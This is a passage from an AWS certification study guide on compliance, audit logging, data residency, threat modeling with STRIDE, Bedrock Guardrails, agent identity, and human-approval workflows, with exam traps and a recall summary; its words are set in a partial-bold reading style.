5. **AWS European Sovereign Cloud**: <b>sepa</b>rate AWS <b>infrast</b>ructure <b>loca</b>ted <b>i</b>n <b>a</b>nd <b>oper</b>ated <b>wit</b>hin <b>t</b>he EU, <b>f</b>or <b>str</b>ict EU <b>sovere</b>ignty <b>nee</b>ds.
6. <b>Compl</b>iance <b>documen</b>tation <b>thro</b>ugh **AWS Artifact**.

**Exam traps**
- "<b>Regul</b>ator <b>requ</b>ires <b>th</b>at <b>ke</b>ys <b>a</b>re <b>nev</b>er <b>sto</b>red <b>i</b>n AWS" → **XKS**.
- "<b>Workl</b>oads <b>mu</b>st <b>st</b>ay <b>o</b>n-<b>pr</b>em <b>b</b>ut <b>u</b>se AWS <b>serv</b>ices" → **Outposts**.
- "<b>N</b>o <b>resou</b>rces <b>outs</b>ide <b>Germ</b>any" → **SCP Region deny (`eu-central-1` only) + residency controls**.

### Audit trails, including AI services (skill 2.4.3)

- **CloudTrail**: <b>o</b>rg <b>tra</b>il, **data events**, **CloudTrail Insights** (<b>dete</b>cts <b>unus</b>ual API <b>acti</b>vity, <b>su</b>ch <b>a</b>s <b>a</b> <b>sud</b>den <b>spi</b>ke <b>i</b>n <b>dele</b>tes), <b>a</b>nd **CloudTrail Lake** (SQL, <b>lo</b>ng-<b>te</b>rm, <b>immut</b>able).
- **Config**: <b>configu</b>ration <b>hist</b>ory (<b>wh</b>at <b>chan</b>ged, <b>wh</b>en).
- **Bedrock**:
  - CloudTrail <b>lo</b>gs **API calls**: `InvokeModel`, `Converse`, **guardrail changes**, <b>mod</b>el <b>acc</b>ess <b>gra</b>nts.
  - **Model invocation logging** <b>reco</b>rds <b>t</b>he **content**.
- **AgentCore**: API <b>cal</b>ls <b>i</b>n CloudTrail, <b>a</b>nd <b>Observa</b>bility <b>tra</b>ces <b>f</b>or <b>age</b>nt <b>reaso</b>ning <b>a</b>nd <b>to</b>ol <b>cal</b>ls.
- **SageMaker**: **ML Lineage Tracking** (<b>whi</b>ch <b>da</b>ta <b>a</b>nd <b>co</b>de <b>prod</b>uced <b>a</b> <b>mod</b>el) <b>a</b>nd **Model Cards** (<b>documen</b>tation <b>o</b>f <b>a</b> <b>mod</b>el's <b>inte</b>nded <b>u</b>se <b>a</b>nd <b>ris</b>ks).
- <b>Prot</b>ect <b>lo</b>gs <b>wi</b>th **S3 Object Lock** <b>a</b>nd <b>integ</b>rity <b>valid</b>ation, <b>a</b>nd **log who reads the audit data** <b>t</b>oo.

**Exam trap:** "<b>Pro</b>ve <b>w</b>ho <b>chan</b>ged <b>a</b> <b>guard</b>rail <b>a</b>nd <b>wh</b>at <b>prom</b>pts <b>we</b>re <b>se</b>nt <b>t</b>o <b>a</b> <b>mod</b>el" → **CloudTrail (guardrail change events) + Bedrock invocation logging (prompt content)**.

### Data residency controls (skill 2.4.4)

**Data residency** = <b>da</b>ta <b>mu</b>st <b>physi</b>cally <b>st</b>ay <b>i</b>n <b>spec</b>ific <b>locat</b>ions. <b>Wa</b>ys <b>i</b>t <b>c</b>an <b>le</b>ak <b>o</b>ut, <b>a</b>nd <b>h</b>ow <b>t</b>o <b>st</b>op <b>ea</b>ch:

| <b>Le</b>ak <b>pa</b>th | <b>Cont</b>rol |
|---|---|
| <b>Some</b>one <b>depl</b>oys <b>i</b>n <b>anot</b>her <b>Reg</b>ion | **SCP Region deny**; <b>man</b>age <b>o</b>pt-<b>i</b>n <b>Regi</b>ons; <b>Con</b>fig <b>rul</b>es <b>det</b>ect <b>resou</b>rces <b>i</b>n <b>unapp</b>roved <b>Regi</b>ons |
| <b>Replic</b>ation <b>cop</b>ies <b>da</b>ta <b>abr</b>oad | <b>Disa</b>ble <b>cro</b>ss-<b>Reg</b>ion <b>replic</b>ation <b>o</b>r <b>all</b>ow <b>i</b>t <b>on</b>ly <b>wit</b>hin <b>t</b>he <b>jurisd</b>iction; SCP/RCP <b>condi</b>tions <b>de</b>ny <b>replic</b>ation <b>configu</b>ration <b>chan</b>ges |
| **Bedrock cross-Region inference** <b>rou</b>tes <b>requ</b>ests <b>t</b>o <b>oth</b>er <b>Regi</b>ons | <b>U</b>se <b>a</b> **geographic inference profile** (<b>f</b>or <b>exam</b>ple <b>t</b>he **EU profile** <b>kee</b>ps <b>infer</b>ence <b>wit</b>hin EU <b>Regi</b>ons), <b>o</b>r <b>i</b>n-<b>Reg</b>ion <b>o</b>n-<b>dem</b>and <b>on</b>ly |
| <b>Back</b>ups <b>cop</b>ied <b>abr</b>oad | AWS <b>Bac</b>kup <b>co</b>py <b>rul</b>es <b>on</b>ly <b>t</b>o <b>appr</b>oved <b>Regi</b>ons |
| <b>Cont</b>ent <b>ser</b>ved <b>glob</b>ally | **CloudFront geo restriction** |
| <b>Migra</b>tion <b>too</b>ls <b>se</b>nd <b>da</b>ta <b>elsew</b>here | <b>Rest</b>rict DMS/DataSync <b>destin</b>ations |

<b>Dep</b>loy **Region-specific stacks** <b>wi</b>th <b>paramet</b>erized IaC <b>a</b>nd **CloudFormation StackSets** <b>targ</b>eted <b>a</b>t <b>appr</b>oved <b>Regi</b>ons.

**Exam traps**
- "<b>Bedr</b>ock <b>mu</b>st <b>ke</b>ep <b>da</b>ta <b>i</b>n <b>t</b>he EU <b>whi</b>le <b>scal</b>ing <b>throu</b>ghput" → **EU geographic cross-Region inference profile**.
- "<b>Prev</b>ent <b>any</b>one <b>fr</b>om <b>config</b>uring <b>replic</b>ation <b>t</b>o <b>n</b>on-EU <b>Regi</b>ons" → **SCP/RCP conditions**.

### Evidence collection and reporting (skill 2.4.5) `[also: SCS]`

<b>T</b>wo <b>diffe</b>rent <b>thi</b>ngs <b>a</b>re <b>eas</b>ily <b>conf</b>used:
- **AWS Artifact**: <b>downl</b>oads **AWS's own** <b>compl</b>iance <b>repo</b>rts <b>a</b>nd <b>certifi</b>cations (**SOC** 1/2/3, **PCI**, **ISO 27001**, FedRAMP), <b>a</b>nd <b>le</b>ts <b>y</b>ou <b>acc</b>ept <b>agree</b>ments <b>su</b>ch <b>a</b>s <b>t</b>he **BAA** (<b>Busi</b>ness <b>Assoc</b>iate <b>Adde</b>ndum, <b>nee</b>ded <b>f</b>or HIPAA <b>hea</b>lth <b>da</b>ta). <b>I</b>t <b>pro</b>ves **AWS's side** <b>o</b>f <b>sha</b>red <b>respons</b>ibility.
- **AWS Audit Manager**: <b>contin</b>uously <b>coll</b>ects <b>evid</b>ence <b>abo</b>ut **your own** <b>cont</b>rols (<b>con</b>fig <b>snaps</b>hots, CloudTrail <b>acti</b>vity, <b>Secu</b>rity <b>H</b>ub <b>che</b>cks), <b>ma</b>ps <b>i</b>t <b>t</b>o <b>frame</b>works (SOC 2, PCI, GDPR, HIPAA…) <b>a</b>nd <b>prod</b>uces **assessment reports** <b>f</b>or <b>audi</b>tors. <b>I</b>t <b>pro</b>ves **your side**.

<b>Al</b>so <b>use</b>ful: <b>Secu</b>rity <b>H</b>ub <b>a</b>nd <b>Con</b>fig <b>compl</b>iance <b>repo</b>rts, CloudTrail <b>La</b>ke <b>quer</b>ies, **AWS Backup Audit Manager** (<b>evid</b>ence <b>th</b>at <b>back</b>ups <b>me</b>et <b>pol</b>icy).

**Exam traps**
- "<b>Audi</b>tors <b>ne</b>ed AWS's ISO <b>certif</b>icate" → **Artifact**.
- "<b>Auto</b>mate <b>evid</b>ence <b>colle</b>ction <b>f</b>or <b>o</b>ur SOC 2 <b>cont</b>rols" → **Audit Manager**.

### Risk assessment and threat modeling (skill 2.4.6)

**Threat modeling** = <b>systema</b>tically <b>ask</b>ing "<b>wh</b>at <b>c</b>an <b>g</b>o <b>wro</b>ng?" **before** <b>buil</b>ding.

1. **Model the system**: <b>ass</b>ets (<b>da</b>ta <b>a</b>nd <b>serv</b>ices), **data flows** <b>a</b>nd **trust boundaries** (<b>whe</b>re <b>da</b>ta <b>cros</b>ses <b>fr</b>om <b>le</b>ss <b>trus</b>ted <b>t</b>o <b>mo</b>re <b>trus</b>ted <b>zon</b>es).
2. **Find threats** <b>wi</b>th **STRIDE**, <b>a</b> <b>check</b>list <b>o</b>f <b>s</b>ix <b>thr</b>eat <b>categ</b>ories.
3. **Rate the risk**: <b>likel</b>ihood × <b>imp</b>act.
4. **Choose mitigations**, <b>th</b>en **validate** <b>th</b>ey <b>wo</b>rk.

<b>Too</b>ls: **Threat Composer** (AWS's <b>op</b>en-<b>sou</b>rce <b>thr</b>eat <b>mode</b>ling <b>to</b>ol), <b>We</b>ll-<b>Archit</b>ected <b>secu</b>rity <b>pil</b>lar <b>revi</b>ews, <b>t</b>he **AWS Security Reference Architecture**.

**STRIDE with AWS mitigations**

| <b>Thr</b>eat | <b>Mean</b>ing | AWS <b>mitig</b>ation |
|---|---|---|
| **S**<b>poof</b>ing | <b>Prete</b>nding <b>t</b>o <b>b</b>e <b>some</b>one <b>el</b>se | <b>Str</b>ong <b>authent</b>ication, MFA, mTLS |
| **T**<b>ampe</b>ring | <b>Modif</b>ying <b>da</b>ta <b>o</b>r <b>co</b>de | <b>Sign</b>ing, <b>Obj</b>ect <b>Lo</b>ck, <b>lea</b>st <b>privi</b>lege |
| **R**<b>epudi</b>ation | <b>Deny</b>ing <b>y</b>ou <b>d</b>id <b>somet</b>hing | <b>Logg</b>ing (CloudTrail), <b>integ</b>rity <b>valid</b>ation |
| **I**<b>nform</b>ation <b>discl</b>osure | <b>Da</b>ta <b>lea</b>ks | <b>Encry</b>ption, <b>acc</b>ess <b>cont</b>rol, <b>da</b>ta <b>perim</b>eter |
| **D**<b>eni</b>al <b>o</b>f <b>serv</b>ice | <b>Mak</b>ing <b>i</b>t <b>unavai</b>lable | <b>Shi</b>eld, WAF, <b>au</b>to <b>scal</b>ing, <b>throt</b>tling |
| **E**<b>leva</b>tion <b>o</b>f <b>privi</b>lege | <b>Gain</b>ing <b>mo</b>re <b>acc</b>ess | <b>Permis</b>sions <b>bound</b>aries, SCPs, <b>Acc</b>ess <b>Anal</b>yzer |

**Continuous risk assessment**: <b>Secu</b>rity <b>H</b>ub <b>sco</b>res, <b>Inspe</b>ctor <b>ri</b>sk <b>sco</b>res, GuardDuty, <b>Trus</b>ted <b>Advi</b>sor, **Resilience Hub** (<b>resil</b>ience <b>ri</b>sk), **Fault Injection Service** <b>experi</b>ments, <b>penetr</b>ation <b>test</b>ing (AWS <b>Secu</b>rity <b>Age</b>nt <b>o</b>r <b>a</b> <b>thi</b>rd <b>par</b>ty).

**Exam trap:** "<b>Systema</b>tically <b>iden</b>tify <b>thre</b>ats <b>i</b>n <b>a</b> <b>n</b>ew <b>archit</b>ecture <b>bef</b>ore <b>buil</b>ding" → **threat modeling (STRIDE, Threat Composer)**.

---

## Task 2.5: Security and responsible AI controls

**Responsible AI** <b>mea</b>ns AI <b>th</b>at <b>i</b>s <b>sa</b>fe, <b>fa</b>ir, <b>transp</b>arent, <b>priv</b>ate <b>a</b>nd <b>und</b>er <b>hum</b>an <b>cont</b>rol. <b>O</b>n <b>t</b>he <b>ex</b>am <b>th</b>is <b>beco</b>mes <b>thr</b>ee <b>conc</b>rete <b>cont</b>rols: **content filtering**, **access control** <b>a</b>nd **human approval**.

### Content filtering with Bedrock Guardrails (skill 2.5.1) `[also: AIP, SCS]`

<b>A</b> **guardrail** <b>i</b>s <b>a</b> <b>pol</b>icy <b>appl</b>ied <b>t</b>o <b>bo</b>th <b>t</b>he **user input** <b>a</b>nd <b>t</b>he **model output**:
- **Content filters**: <b>ha</b>te, <b>insu</b>lts, <b>sex</b>ual <b>cont</b>ent, <b>viol</b>ence <b>a</b>nd <b>misco</b>nduct, <b>a</b>t <b>adjus</b>table <b>stre</b>ngth, <b>f</b>or <b>te</b>xt <b>a</b>nd <b>ima</b>ges.
- **Prompt attack detection**: <b>blo</b>cks *<b>jailb</b>reaks* (<b>tric</b>king <b>t</b>he <b>mod</b>el <b>in</b>to <b>igno</b>ring <b>i</b>ts <b>rul</b>es) <b>a</b>nd *<b>pro</b>mpt <b>injec</b>tion* (<b>malic</b>ious <b>instru</b>ctions <b>hid</b>den <b>i</b>n <b>inp</b>ut <b>o</b>r <b>docum</b>ents).
- **Denied topics**: <b>descr</b>ibed <b>i</b>n <b>natu</b>ral <b>lang</b>uage (<b>f</b>or <b>exam</b>ple "<b>inves</b>tment <b>adv</b>ice"), <b>a</b>nd <b>t</b>he <b>guard</b>rail <b>blo</b>cks <b>convers</b>ations <b>abo</b>ut <b>th</b>em.
- **Word filters**: <b>profa</b>nity <b>o</b>r <b>cus</b>tom <b>wor</b>ds.
- **Sensitive information filters**: **block or mask PII** (<b>nam</b>es, <b>ca</b>rd <b>numb</b>ers <b>a</b>nd <b>s</b>o <b>o</b>n) <b>a</b>nd <b>cus</b>tom <b>reg</b>ex <b>patt</b>erns (<b>f</b>or <b>exam</b>ple <b>inte</b>rnal <b>acco</b>unt <b>num</b>ber <b>form</b>ats).
- **Contextual grounding check**: <b>blo</b>cks <b>answ</b>ers <b>n</b>ot <b>suppo</b>rted <b>b</b>y <b>t</b>he <b>sou</b>rce <b>docum</b>ents (<b>redu</b>ces <b>halluci</b>nation <b>i</b>n RAG).
- **Automated Reasoning checks**: <b>ver</b>ify <b>answ</b>ers <b>agai</b>nst <b>for</b>mal <b>rul</b>es <b>y</b>ou <b>def</b>ine (<b>f</b>or <b>exam</b>ple HR <b>pol</b>icy <b>log</b>ic) <b>wi</b>th <b>mathem</b>atical <b>pro</b>of.

<b>H</b>ow <b>y</b>ou <b>u</b>se <b>i</b>t:
- <b>Att</b>ach <b>a</b> <b>guard</b>rail (<b>wi</b>th <b>a</b> <b>vers</b>ion) <b>t</b>o <b>Bedr</b>ock <b>cal</b>ls, <b>o</b>r <b>ca</b>ll **`ApplyGuardrail`** <b>t</b>o <b>che</b>ck <b>te</b>xt <b>fr</b>om **any** <b>mod</b>el, <b>inclu</b>ding <b>on</b>es <b>outs</b>ide <b>Bedr</b>ock.
- **Enforce** <b>i</b>t: <b>a</b>n IAM <b>pol</b>icy <b>condi</b>tion **`bedrock:GuardrailIdentifier`** <b>den</b>ies <b>mod</b>el <b>cal</b>ls <b>th</b>at <b>d</b>on't <b>u</b>se <b>t</b>he <b>appr</b>oved <b>guard</b>rail.
- CloudWatch <b>metr</b>ics <b>a</b>nd <b>lo</b>gs <b>sh</b>ow <b>wh</b>en <b>t</b>he <b>guard</b>rail <b>inter</b>vened.

<b>Wid</b>er <b>compl</b>iance <b>cont</b>rols <b>f</b>or GenAI: <b>mod</b>el <b>all</b>ow-<b>lis</b>ts (SCP), <b>Reg</b>ion/<b>geogr</b>aphy <b>cont</b>rols, <b>invoc</b>ation <b>logg</b>ing <b>wi</b>th <b>reten</b>tion, **removing PII before indexing** <b>docum</b>ents <b>in</b>to <b>a</b> <b>Knowl</b>edge <b>Ba</b>se, <b>evalua</b>tions <b>f</b>or <b>bi</b>as <b>a</b>nd <b>toxi</b>city, <b>Mod</b>el <b>Car</b>ds, <b>hum</b>an <b>rev</b>iew.

**Exam trap:** "<b>Blo</b>ck <b>finan</b>cial <b>adv</b>ice <b>a</b>nd <b>ma</b>sk <b>acco</b>unt <b>numb</b>ers <b>i</b>n <b>respo</b>nses <b>acr</b>oss <b>a</b>ll <b>ap</b>ps" → **Guardrails (denied topic + sensitive information filter), enforced with the IAM guardrail condition**.

### Access control for generative and agentic AI (skill 2.5.2) `[also: AIP]`

<b>Age</b>nts *<b>a</b>ct*: <b>th</b>ey <b>ca</b>ll APIs, <b>re</b>ad <b>da</b>ta <b>a</b>nd <b>se</b>nd <b>ema</b>ils. <b>S</b>o <b>acc</b>ess <b>cont</b>rol <b>h</b>as <b>t</b>wo <b>direc</b>tions.

**Amazon Bedrock AgentCore Identity**
- **Inbound authentication**, <b>mean</b>ing <b>w</b>ho <b>m</b>ay <b>inv</b>oke <b>t</b>he <b>age</b>nt: IAM (SigV4) <b>o</b>r OAuth/JWT <b>tok</b>ens <b>fr</b>om <b>Cogn</b>ito, <b>Ok</b>ta, <b>Ent</b>ra ID <b>a</b>nd <b>simi</b>lar.
- **Outbound credential management**, <b>mean</b>ing <b>h</b>ow <b>t</b>he <b>age</b>nt <b>reac</b>hes <b>too</b>ls:
  - <b>A</b> <b>sec</b>ure **token vault** <b>sto</b>res OAuth <b>tok</b>ens <b>a</b>nd API <b>ke</b>ys, <b>s</b>o <b>age</b>nt <b>co</b>de <b>nev</b>er <b>hol</b>ds <b>r</b>aw <b>secr</b>ets.
  - **On behalf of a user**: <b>t</b>he <b>us</b>er <b>cons</b>ents <b>on</b>ce (OAuth), <b>a</b>nd <b>t</b>he <b>age</b>nt <b>th</b>en <b>us</b>es **that user's scoped token**. <b>I</b>t <b>c</b>an <b>on</b>ly <b>s</b>ee <b>wh</b>at <b>t</b>he <b>us</b>er <b>c</b>an <b>s</b>ee.
  - **As itself**: <b>wi</b>th <b>i</b>ts <b>o</b>wn **workload identity** <b>f</b>or <b>sys</b>tem-<b>lev</b>el <b>too</b>ls.
- <b>Integ</b>rates <b>wi</b>th AgentCore <b>Gate</b>way <b>a</b>nd <b>Runt</b>ime. <b>Acti</b>vity <b>i</b>s <b>audi</b>ted <b>i</b>n CloudTrail.

<b>Oth</b>er <b>cont</b>rols:
- <b>A</b> <b>lea</b>st-<b>privi</b>lege IAM <b>ro</b>le <b>f</b>or <b>t</b>he <b>age</b>nt <b>a</b>nd <b>f</b>or **each tool** (<b>ea</b>ch <b>Lam</b>bda's <b>o</b>wn <b>ro</b>le).
- **AgentCore Policy** <b>rul</b>es <b>o</b>n <b>to</b>ol <b>cal</b>ls.
- <b>Bedr</b>ock <b>Age</b>nts **user confirmation** / **return of control**.
- **Knowledge Base metadata filters** <b>matc</b>hing <b>t</b>he <b>us</b>er's <b>entitl</b>ements.
- **Verified Permissions** <b>f</b>or <b>a</b>pp-<b>lev</b>el <b>decis</b>ions, <b>sess</b>ion <b>isola</b>tion, <b>quo</b>tas <b>a</b>nd <b>throt</b>tling.

**Exam trap:** "<b>Age</b>nt <b>mu</b>st <b>acc</b>ess <b>ea</b>ch <b>us</b>er's <b>cale</b>ndar <b>a</b>nd CRM <b>wi</b>th <b>th</b>at <b>us</b>er's <b>o</b>wn <b>permis</b>sions" → **AgentCore Identity (OAuth on behalf of the user)**.

### Human oversight and approval workflows (skill 2.5.3)

**Human-in-the-loop** <b>mea</b>ns <b>a</b> <b>per</b>son <b>mu</b>st <b>appr</b>ove <b>bef</b>ore <b>a</b>n AI (<b>o</b>r <b>autom</b>ation) <b>tak</b>es <b>a</b> <b>consequ</b>ential <b>act</b>ion.

**AWS Step Functions with a task token** <b>i</b>s <b>t</b>he <b>stan</b>dard <b>des</b>ign:
1. <b>A</b>n <b>age</b>nt <b>o</b>r <b>proc</b>ess <b>prop</b>oses <b>a</b>n <b>act</b>ion (<b>f</b>or <b>exam</b>ple "<b>ref</b>und $800").
2. <b>T</b>he <b>work</b>flow <b>reac</b>hes <b>a</b> **`.waitForTaskToken`** <b>st</b>ep <b>a</b>nd **pauses**, <b>gener</b>ating <b>a</b> <b>uni</b>que <b>tok</b>en.
3. <b>T</b>he <b>tok</b>en <b>i</b>s <b>se</b>nt <b>t</b>o <b>a</b>n <b>appr</b>over, <b>f</b>or <b>exam</b>ple <b>b</b>y <b>a</b>n **email via SNS with Approve/Reject links** <b>th</b>at <b>ca</b>ll **API Gateway → Lambda**.
4. <b>T</b>he <b>Lam</b>bda <b>cal</b>ls **`SendTaskSuccess`** (<b>appr</b>oved) <b>o</b>r **`SendTaskFailure`** (<b>reje</b>cted) <b>wi</b>th <b>t</b>he <b>tok</b>en, <b>a</b>nd <b>t</b>he <b>work</b>flow <b>resu</b>mes <b>do</b>wn <b>t</b>he <b>matc</b>hing <b>bra</b>nch.
5. **Timeouts** <b>esca</b>late <b>i</b>f <b>nob</b>ody <b>resp</b>onds. <b>Eve</b>ry <b>st</b>ep <b>i</b>s <b>reco</b>rded <b>i</b>n <b>t</b>he **execution history** (<b>t</b>he <b>aud</b>it <b>tra</b>il).

<b>Oth</b>er <b>mecha</b>nisms:
- <b>Bedr</b>ock <b>Age</b>nts **user confirmation** <b>a</b>nd **return of control**.
- **Amazon Augmented AI (A2I)**: <b>se</b>nd **low-confidence** ML <b>predic</b>tions <b>t</b>o <b>hum</b>an <b>revie</b>wers.
- **CodePipeline manual approval** <b>bef</b>ore <b>relea</b>sing <b>n</b>ew <b>mod</b>els <b>o</b>r <b>prom</b>pts.
- **Systems Manager Change Manager** <b>appro</b>vals <b>f</b>or <b>operat</b>ional <b>chan</b>ges.

**Exam trap:** "AI <b>age</b>nt <b>m</b>ay <b>dra</b>ft <b>refu</b>nds, <b>b</b>ut <b>a</b> <b>mana</b>ger <b>mu</b>st <b>appr</b>ove <b>bef</b>ore <b>execu</b>tion, <b>wi</b>th <b>a</b>n <b>aud</b>it <b>tra</b>il" → **Step Functions task token approval workflow**.

---

## Gotchas and exam traps

- <b>Pol</b>icy <b>evalu</b>ation: **explicit Deny wins**. SCPs, RCPs <b>a</b>nd <b>bound</b>aries <b>a</b>re **ceilings**, <b>nev</b>er <b>gra</b>nts.
- <b>Workf</b>orce → **Identity Center + SAML + SCIM**. <b>Custo</b>mers → **Cognito**. <b>Po</b>ds → **EKS Pod Identity**. <b>O</b>n-<b>pr</b>em / <b>oth</b>er <b>clo</b>uds → **Roles Anywhere** <b>o</b>r OIDC. CI/CD → **OIDC role**.
- <b>Thi</b>rd-<b>par</b>ty <b>ven</b>dor → <b>ro</b>le <b>wi</b>th <b>a</b>n **external ID**. <b>Deleg</b>ated <b>ro</b>le <b>crea</b>tion → **permissions boundary**.
- <b>Da</b>ta <b>perim</b>eter = **SCP (`aws:ResourceOrgID`) + RCP (`aws:PrincipalOrgID`) + VPC endpoint policies**.
- **Customer managed keys** <b>f</b>or <b>cont</b>rol, <b>aud</b>it <b>a</b>nd <b>cro</b>ss-<b>acco</b>unt <b>shar</b>ing. AWS <b>mana</b>ged <b>ke</b>ys <b>c</b>an't <b>b</b>e <b>sha</b>red.
- **Multi-Region keys** <b>f</b>or <b>decry</b>pting <b>i</b>n <b>t</b>he DR <b>Reg</b>ion. **Bucket Keys** <b>f</b>or KMS <b>co</b>st <b>a</b>nd <b>throt</b>tling.
- CloudHSM / XKS <b>on</b>ly <b>wh</b>en <b>regul</b>ation <b>dema</b>nds <b>so</b>le <b>cont</b>rol <b>o</b>r <b>ke</b>ys <b>outs</b>ide AWS. <b>Other</b>wise <b>u</b>se KMS.
- **ML-KEM** = <b>k</b>ey <b>exch</b>ange (<b>hyb</b>rid PQ TLS). **ML-DSA** = <b>signa</b>tures (KMS <b>ke</b>ys).
- SCPs **don't affect the management account**. <b>Reg</b>ion <b>de</b>ny <b>nee</b>ds **`NotAction`** <b>f</b>or <b>glo</b>bal <b>serv</b>ices.
- <b>Bedr</b>ock **invocation logging is off by default**. CloudTrail **doesn't** <b>cont</b>ain <b>pro</b>mpt <b>cont</b>ent.
- <b>Bedr</b>ock <b>resid</b>ency → **geographic inference profiles**.
- **Artifact** = AWS's <b>repo</b>rts. **Audit Manager** = <b>evid</b>ence <b>f</b>or <b>yo</b>ur <b>cont</b>rols.
- <b>Hum</b>an <b>appr</b>oval → **Step Functions task token**.
- AgentCore <b>Iden</b>tity = <b>inbo</b>und <b>au</b>th + <b>outb</b>ound <b>o</b>n-<b>beh</b>alf-<b>o</b>f <b>creden</b>tials.

## Quick-recall summary

- **Identity**: <b>pol</b>icy <b>typ</b>es <b>a</b>nd <b>evalu</b>ation, <b>Iden</b>tity <b>Cen</b>ter (SAML/SCIM), <b>Cogn</b>ito (<b>us</b>er <b>poo</b>ls, OAuth <b>flo</b>ws, <b>iden</b>tity <b>poo</b>ls), <b>Veri</b>fied <b>Permis</b>sions, <b>P</b>od <b>Iden</b>tity, <b>rol</b>es/STS/<b>exte</b>rnal ID/<b>bound</b>aries/<b>sess</b>ion <b>poli</b>cies/ABAC, <b>da</b>ta <b>perim</b>eter (SCP/RCP/<b>endp</b>oint <b>poli</b>cies), <b>Acc</b>ess <b>Anal</b>yzer, <b>Veri</b>fied <b>Acc</b>ess, <b>Rol</b>es <b>Anyw</b>here.
- **Encryption**: <b>enve</b>lope <b>encry</b>ption, KMS <b>k</b>ey <b>typ</b>es, <b>k</b>ey <b>poli</b>cies, <b>rota</b>tion, <b>mul</b>ti-<b>Reg</b>ion <b>ke</b>ys, XKS; TLS 1.3, ACM, <b>Priv</b>ate CA, mTLS; CloudHSM; <b>po</b>st-<b>quan</b>tum (ML-KEM <b>hyb</b>rid TLS, ML-DSA <b>ke</b>ys, <b>cry</b>pto-<b>agil</b>ity).
- **Governance**: <b>Organiz</b>ations OU <b>des</b>ign, <b>Cont</b>rol <b>Tow</b>er (<b>cont</b>rols, <b>Acco</b>unt <b>Fact</b>ory, AFT), <b>centra</b>lized <b>logg</b>ing (<b>o</b>rg <b>tra</b>il, <b>Con</b>fig <b>aggre</b>gator, <b>Secu</b>rity <b>La</b>ke, <b>Bedr</b>ock <b>invoc</b>ation <b>lo</b>gs), RAM <b>shar</b>ing, SCPs/RCPs/<b>declar</b>ative <b>poli</b>cies, <b>Con</b>fig <b>rul</b>es <b>a</b>nd <b>Secu</b>rity <b>H</b>ub CSPM, <b>Inspe</b>ctor <b>a</b>nd <b>Pat</b>ch <b>Mana</b>ger.
- **Compliance**: <b>da</b>ta <b>prote</b>ction <b>check</b>list, <b>sovere</b>ignty (<b>Reg</b>ion <b>cont</b>rols, XKS/CloudHSM, <b>Nit</b>ro, <b>Outp</b>osts, <b>Euro</b>pean <b>Sover</b>eign <b>Clo</b>ud), AI <b>aud</b>it <b>tra</b>ils, <b>resid</b>ency <b>le</b>ak <b>pat</b>hs, <b>Arti</b>fact <b>v</b>s <b>Aud</b>it <b>Mana</b>ger, STRIDE <b>thr</b>eat <b>mode</b>ling.
- **Responsible AI**: <b>Guard</b>rails (<b>a</b>nd <b>enfor</b>cing <b>th</b>em), AgentCore <b>Iden</b>tity, <b>St</b>ep <b>Funct</b>ions <b>hum</b>an <b>appr</b>oval, A2I.
